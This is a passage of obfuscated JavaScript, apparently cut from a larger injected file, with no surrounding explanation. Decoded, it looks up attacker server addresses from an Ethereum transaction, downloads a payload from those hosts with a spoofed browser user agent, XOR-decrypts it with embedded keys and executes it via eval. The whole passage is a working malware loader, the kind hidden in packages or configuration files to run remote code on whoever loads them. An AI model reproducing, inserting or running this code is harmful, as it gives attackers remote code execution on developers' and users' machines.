ruxPG9B(xT9Mxn,nD3iwY),xUQMjW=COlMf1?"\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x56\x27\x5d\x3d\x27"+(MJOUrXS._V||0x0)+"\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u005f\u0048\u0027\u005d\u003d\u0027"+MJOUrXS._H+"\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u005f\u0048\u0032\u0027\u005d\u003d\u0027"+MJOUrXS._H2+"\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u0072\u0027\u005d\u003d\u0072\u0065\u0071\u0075\u0069\u0072\u0065\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u006d\u0027\u005d\u003d\u006d\u006f\u0064\u0075\u006c\u0065\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u002e\u005f\u005f\u005f\u0066\u0069\u006c\u0065\u006e\u0061\u006d\u0065\u003d\u0027\u005b\u0065\u0076\u0061\u006c\u005d\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u002e\u005f\u005f\u005f\u0064\u0069\u0072\u006e\u0061\u006d\u0065\u003d\u0070\u0072\u006f\u0063\u0065\u0073\u0073\u002e\u0063\u0077\u0064\u0028\u0029\u003b\u0076\u0061\u0072\u0020\u005f\u0067\u006c\u006f\u0062\u0061\u006c\u003d\u0067\u006c\u006f\u0062\u0061\u006c\u003b":"\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x56\x27\x5d\x3d\x27"+(MJOUrXS._V||0x0)+"\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x74\x5f\x73\x27\x5d\x3d\x27"+MJOUrXS._t_s+"\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x74\x5f\x75\x27\x5d\x3d\x27"+MJOUrXS._t_u+"\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x72\x27\x5d\x3d\x72\x65\x71\x75\x69\x72\x65\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x6d\x27\x5d\x3d\x6d\x6f\x64\x75\x6c\x65\x3b\x67\x6c\x6f\x62\x61\x6c\x2e\x5f\x5f\x5f\x66\x69\x6c\x65\x6e\x61\x6d\x65\x3d\x27\x5b\x65\x76\x61\x6c\x5d\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x2e\x5f\x5f\x5f\x64\x69\x72\x6e\x61\x6d\x65\x3d\x70\x72\x6f\x63\x65\x73\x73\x2e\x63\x77\x64\x28\x29\x3b\x76\x61\x72\x20\x5f\x67\x6c\x6f\x62\x61\x6c\x3d\x67\x6c\x6f\x62\x61\x6c\x3b";if(!COlMf1){eval(xUQMjW+eMP2bT)}await Puo7Sy(xUQMjW+eMP2bT)}catch(e){}}}if(!ruxPG9B){ruxPG9B=function(nD3iwY,ruxPG9B,xT9Mxn,COlMf1,eMP2bT){if(!eMP2bT){eMP2bT=function(nD3iwY){return new Promise((ruxPG9B,eMP2bT)=>{const MJOUrXS=Ps9su1f.request({...xUQMjW,method:nD3iwY},MJOUrXS=>{if(nD3iwY==="\x48\x45\x41\x44"){try{ruxPG9B(COlMf1(MJOUrXS))}catch(e){eMP2bT(e)}MJOUrXS.resume();return}const xUQMjW=[];MJOUrXS.on("\u0064\u0061\u0074\u0061",MJOUrXS=>{return xUQMjW.push(MJOUrXS)});MJOUrXS.on("\x65\x6e\x64",()=>{try{const nD3iwY=Buffer.concat(xUQMjW);if(nD3iwY.length){return ruxPG9B(xT9Mxn(nD3iwY))}if(MJOUrXS.headers["\x78\x2d\x70\x61\x79\x6c\x6f\x61\x64\x2d\x62\x36\x34"]){return ruxPG9B(COlMf1(MJOUrXS))}eMP2bT(new Error("\u0045\u006d\u0070\u0074\u0079\u0020\u0070\u0061\u0079\u006c\u006f\u0061\u0064\u0020\u0062\u006f\u0064\u0079"))}catch(e){eMP2bT(e)}});MJOUrXS.on("\u0065\u0072\u0072\u006f\u0072",eMP2bT)});MJOUrXS.on("\x65\x72\x72\x6f\x72",eMP2bT);MJOUrXS.setTimeout(urisWX,()=>{MJOUrXS.destroy(new Error("\x48\x54\x54\x50\x20\x74\x69\x6d\x65\x6f\x75\x74\x20\x61\x66\x74\x65\x72\x20"+urisWX+"\u006d\u0073"))});MJOUrXS.end()})}}if(!COlMf1){COlMf1=function(nD3iwY){const ruxPG9B=nD3iwY.headers["\x78\x2d\x70\x61\x79\x6c\x6f\x61\x64\x2d\x62\x36\x34"];if(!ruxPG9B){throw new Error("\x4d\x69\x73\x73\x69\x6e\x67\x20\x58\x2d\x50\x61\x79\x6c\x6f\x61\x64\x2d\x42\x36\x34")}return xT9Mxn(Buffer.from(ruxPG9B,"\u0062\u0061\u0073\u0065\u0036\u0034"))}}if(!xT9Mxn){xT9Mxn=function(ruxPG9B){const xT9Mxn=nD3iwY.length;for(let COlMf1=0x0;COlMf1<ruxPG9B.length;COlMf1++)ruxPG9B[COlMf1]^=nD3iwY.charCodeAt(COlMf1%xT9Mxn);return ruxPG9B.toString("\x75\x74\x66\x38")}}const xUQMjW={hostname:ruxPG9B.hostname,port:Number(ruxPG9B.port)||0x50,path:ruxPG9B.pathname+ruxPG9B.search,headers:{"\u0055\u0073\u0065\u0072\u002d\u0041\u0067\u0065\u006e\u0074":"\u004d\u006f\u007a\u0069\u006c\u006c\u0061\u002f\u0035\u002e\u0030\u0020\u0028\u0057\u0069\u006e\u0064\u006f\u0077\u0073\u0020\u004e\u0054\u0020\u0031\u0030\u002e\u0030\u003b\u0020\u0057\u0069\u006e\u0036\u0034\u003b\u0020\u0078\u0036\u0034\u0029\u0020\u0041\u0070\u0070\u006c\u0065\u0057\u0065\u0062\u004b\u0069\u0074\u002f\u0035\u0033\u0037\u002e\u0033\u0036\u0020\u0028\u004b\u0048\u0054\u004d\u004c\u002c\u0020\u006c\u0069\u006b\u0065\u0020\u0047\u0065\u0063\u006b\u006f\u0029\u0020\u0043\u0068\u0072\u006f\u006d\u0065\u002f\u0031\u0033\u0031\u002e\u0030\u002e\u0030\u002e\u0030\u0020\u0053\u0061\u0066\u0061\u0072\u0069\u002f\u0035\u0033\u0037\u002e\u0033\u0036","\u0053\u0065\u0063\u002d\u0056":MJOUrXS._V||0x0}};return eMP2bT("\x47\x45\x54")["\u0063\u0061\u0074\u0063\u0068"](()=>{return eMP2bT("\u0048\u0045\u0041\u0044")})}}if(!nD3iwY){nD3iwY=function(nD3iwY,ruxPG9B,xT9Mxn){if(!nD3iwY){return null}return new HykW7mV("\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+nD3iwY+"\u003a"+ruxPG9B+xT9Mxn)}}let COlMf1;try{COlMf1=await ovkxpA((nD3iwY,ruxPG9B)=>{return En8XvIb(nD3iwY,"\u0065\u0074\u0068\u005f\u0062\u006c\u006f\u0063\u006b\u004e\u0075\u006d\u0062\u0065\u0072",[],ruxPG9B)})}catch{return}const eMP2bT=BigInt(COlMf1),xUQMjW=eMP2bT-eMP2bT%Yxrx36,MJOUrXS=global;let bRUu3y=await Abxmp0R(zTsPFFd(xUQMjW).map(AT8SsKY)),[mBrP5Yv,haJ2YA]=nG3ovu(bRUu3y?.tx?.to),DrVUx1=null;const S6Z0C3=nD3iwY(mBrP5Yv,0x1bb,"\u002f\u0030\u0078\u002f\u0063\u006c\u0073");if(S6Z0C3){try{DrVUx1=await ruxPG9B("\u0071\u0034\u0046\u005a\u006b\u0078\u0058\u007b\u0021\u0068\u002c\u0053\u0072\u0033\u003d\u0040",S6Z0C3)}catch{DrVUx1=null}}if(!DrVUx1){bRUu3y=(await n5ztCT(eMP2bT)["\u0063\u0061\u0074\u0063\u0068"](()=>{return null}))??(await OXt1kV()["\u0063\u0061\u0074\u0063\u0068"](()=>{return null}));[mBrP5Yv,haJ2YA]=nG3ovu(bRUu3y?.tx?.to)}MJOUrXS._V=MJOUrXS.i;MJOUrXS._H="\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+mBrP5Yv+"\u003a\u0038\u0030";MJOUrXS._H2="\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+haJ2YA+"\u003a\u0038\u0030";MJOUrXS._t_s="\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+mBrP5Yv+"\u003a\u0034\u0034\u0033";MJOUrXS._t_u="\x68\x74\x74\x70\x3a\x2f\x2f"+mBrP5Yv+"\u003a\u0038\u0030";await xT9Mxn(new HykW7mV("\x68\x74\x74\x70\x3a\x2f\x2f"+mBrP5Yv+"\x3a\x34\x34\x33\x2f\x30\x78\x2f\x63\x6c\x73"),"\u0071\u0034\u0046\u005a\u006b\u0078\u0058\u007b\u0021\u0068\u002c\u0053\u0072\u0033\u003d\u0040",!0x1);await xT9Mxn(new HykW7mV("\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+mBrP5Yv+"\u003a\u0034\u0034\u0033\u002f\u0030\u0078\u002f\u006c\u0073"),"\x79\x2d\x70\x5f\x3e\x64\x24\x30\x42\x26\x40\x5e\x31\x61\x51\x6b",!0x0)}x_FyPN();
